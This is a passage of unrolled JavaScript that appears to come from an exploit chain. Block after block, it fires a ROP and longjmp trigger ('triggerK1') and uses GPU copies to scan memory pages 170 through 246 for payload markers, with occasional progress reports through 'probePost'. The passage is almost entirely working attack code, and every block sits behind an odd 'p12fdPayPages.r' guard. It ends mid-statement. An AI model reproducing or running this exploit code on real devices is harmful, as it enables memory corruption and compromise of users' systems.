      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[170] = ss;
      if (ss.pays > 0) p12fdPayPages.push(170);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(171), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[171] = ss;
      if (ss.pays > 0) p12fdPayPages.push(171);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(172), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[172] = ss;
      if (ss.pays > 0) p12fdPayPages.push(172);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(173), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[173] = ss;
      if (ss.pays > 0) p12fdPayPages.push(173);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(174), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[174] = ss;
      if (ss.pays > 0) p12fdPayPages.push(174);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(175), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[175] = ss;
      if (ss.pays > 0) p12fdPayPages.push(175);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(176), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[176] = ss;
      if (ss.pays > 0) p12fdPayPages.push(176);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(177), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[177] = ss;
      if (ss.pays > 0) p12fdPayPages.push(177);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(178), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[178] = ss;
      if (ss.pays > 0) p12fdPayPages.push(178);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(179), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[179] = ss;
      if (ss.pays > 0) p12fdPayPages.push(179);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(180), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[180] = ss;
      if (ss.pays > 0) p12fdPayPages.push(180);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(181), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[181] = ss;
      if (ss.pays > 0) p12fdPayPages.push(181);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(182), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[182] = ss;
      if (ss.pays > 0) p12fdPayPages.push(182);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(183), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[183] = ss;
      if (ss.pays > 0) p12fdPayPages.push(183);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(184), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[184] = ss;
      if (ss.pays > 0) p12fdPayPages.push(184);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(185), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[185] = ss;
      if (ss.pays > 0) p12fdPayPages.push(185);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(186), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[186] = ss;
      if (ss.pays > 0) p12fdPayPages.push(186);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(187), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[187] = ss;
      if (ss.pays > 0) p12fdPayPages.push(187);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(188), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[188] = ss;
      if (ss.pays > 0) p12fdPayPages.push(188);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(189), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[189] = ss;
      if (ss.pays > 0) p12fdPayPages.push(189);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(190), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[190] = ss;
      if (ss.pays > 0) p12fdPayPages.push(190);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(191), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[191] = ss;
      if (ss.pays > 0) p12fdPayPages.push(191);
      probePost('p12fd-scan-progress', 'p=191|payPages=' + p12fdPayPages.length);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(192), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[192] = ss;
      if (ss.pays > 0) p12fdPayPages.push(192);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(193), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[193] = ss;
      if (ss.pays > 0) p12fdPayPages.push(193);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(194), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[194] = ss;
      if (ss.pays > 0) p12fdPayPages.push(194);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(195), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[195] = ss;
      if (ss.pays > 0) p12fdPayPages.push(195);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(196), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[196] = ss;
      if (ss.pays > 0) p12fdPayPages.push(196);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(197), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[197] = ss;
      if (ss.pays > 0) p12fdPayPages.push(197);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(198), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[198] = ss;
      if (ss.pays > 0) p12fdPayPages.push(198);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(199), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[199] = ss;
      if (ss.pays > 0) p12fdPayPages.push(199);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(200), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[200] = ss;
      if (ss.pays > 0) p12fdPayPages.push(200);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(201), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[201] = ss;
      if (ss.pays > 0) p12fdPayPages.push(201);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(202), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[202] = ss;
      if (ss.pays > 0) p12fdPayPages.push(202);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(203), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[203] = ss;
      if (ss.pays > 0) p12fdPayPages.push(203);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(204), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[204] = ss;
      if (ss.pays > 0) p12fdPayPages.push(204);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(205), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[205] = ss;
      if (ss.pays > 0) p12fdPayPages.push(205);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(206), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[206] = ss;
      if (ss.pays > 0) p12fdPayPages.push(206);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(207), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[207] = ss;
      if (ss.pays > 0) p12fdPayPages.push(207);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(208), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[208] = ss;
      if (ss.pays > 0) p12fdPayPages.push(208);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(209), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[209] = ss;
      if (ss.pays > 0) p12fdPayPages.push(209);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(210), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[210] = ss;
      if (ss.pays > 0) p12fdPayPages.push(210);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(211), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[211] = ss;
      if (ss.pays > 0) p12fdPayPages.push(211);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(212), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[212] = ss;
      if (ss.pays > 0) p12fdPayPages.push(212);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(213), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[213] = ss;
      if (ss.pays > 0) p12fdPayPages.push(213);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(214), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[214] = ss;
      if (ss.pays > 0) p12fdPayPages.push(214);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(215), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[215] = ss;
      if (ss.pays > 0) p12fdPayPages.push(215);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(216), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[216] = ss;
      if (ss.pays > 0) p12fdPayPages.push(216);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(217), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[217] = ss;
      if (ss.pays > 0) p12fdPayPages.push(217);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(218), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[218] = ss;
      if (ss.pays > 0) p12fdPayPages.push(218);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(219), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[219] = ss;
      if (ss.pays > 0) p12fdPayPages.push(219);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(220), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[220] = ss;
      if (ss.pays > 0) p12fdPayPages.push(220);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(221), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[221] = ss;
      if (ss.pays > 0) p12fdPayPages.push(221);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(222), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[222] = ss;
      if (ss.pays > 0) p12fdPayPages.push(222);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(223), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[223] = ss;
      if (ss.pays > 0) p12fdPayPages.push(223);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(224), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[224] = ss;
      if (ss.pays > 0) p12fdPayPages.push(224);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(225), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[225] = ss;
      if (ss.pays > 0) p12fdPayPages.push(225);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(226), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[226] = ss;
      if (ss.pays > 0) p12fdPayPages.push(226);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(227), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[227] = ss;
      if (ss.pays > 0) p12fdPayPages.push(227);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(228), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[228] = ss;
      if (ss.pays > 0) p12fdPayPages.push(228);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(229), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[229] = ss;
      if (ss.pays > 0) p12fdPayPages.push(229);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(230), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[230] = ss;
      if (ss.pays > 0) p12fdPayPages.push(230);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(231), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[231] = ss;
      if (ss.pays > 0) p12fdPayPages.push(231);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(232), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[232] = ss;
      if (ss.pays > 0) p12fdPayPages.push(232);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(233), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[233] = ss;
      if (ss.pays > 0) p12fdPayPages.push(233);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(234), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[234] = ss;
      if (ss.pays > 0) p12fdPayPages.push(234);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(235), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[235] = ss;
      if (ss.pays > 0) p12fdPayPages.push(235);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(236), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[236] = ss;
      if (ss.pays > 0) p12fdPayPages.push(236);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(237), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[237] = ss;
      if (ss.pays > 0) p12fdPayPages.push(237);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(238), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[238] = ss;
      if (ss.pays > 0) p12fdPayPages.push(238);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(239), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[239] = ss;
      if (ss.pays > 0) p12fdPayPages.push(239);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(240), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[240] = ss;
      if (ss.pays > 0) p12fdPayPages.push(240);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(241), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[241] = ss;
      if (ss.pays > 0) p12fdPayPages.push(241);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(242), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[242] = ss;
      if (ss.pays > 0) p12fdPayPages.push(242);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(243), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[243] = ss;
      if (ss.pays > 0) p12fdPayPages.push(243);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(244), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[244] = ss;
      if (ss.pays > 0) p12fdPayPages.push(244);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(245), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[245] = ss;
      if (ss.pays > 0) p12fdPayPages.push(245);
    }
    if (p12fdPayPages.r) {
      p12_setup_gpu_copy(p12fdPageVa(246), 0x1000); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
      const ss = p12fdScanPage(p12_dst_off);
      p12fdScans[246] = ss;
      if (ss.pays > 0) p12fdPayPages.push(246);
    }
    if (p12fdPayPages.r) {
